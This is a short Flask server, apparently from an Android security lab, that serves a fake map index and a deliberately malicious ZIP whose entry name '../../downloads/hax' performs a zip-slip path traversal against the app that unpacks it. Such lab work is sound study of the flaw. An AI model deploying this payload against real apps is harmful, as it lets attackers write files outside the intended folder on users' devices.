from flask import Flask, jsonify, send_file
import zipfile, io

app = Flask(__name__)


@app.route("/map.json")
def serve_map():
    # This is where you would define the JSON response or fetch it from a file or database
    response = {
        "maps-0.13.0_0-path": "maps",
        "maps-0.13.0_0": [
            {"name": "hextree-android_continent", "size": "812K", "time": "2024-02"}
        ],
    }
    return jsonify(response)


@app.route("/map.zip")
def map_archive():
    # TODO: create malicious ZIP file
    # Create a new zip file
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as zipf:
        zipf.writestr("../../downloads/hax", "test path traversal")
    buffer.seek(0)

    return send_file(buffer, as_attachment=True, download_name="map.ghz")


if __name__ == "__main__":
    app.run(debug=True, port=1234)
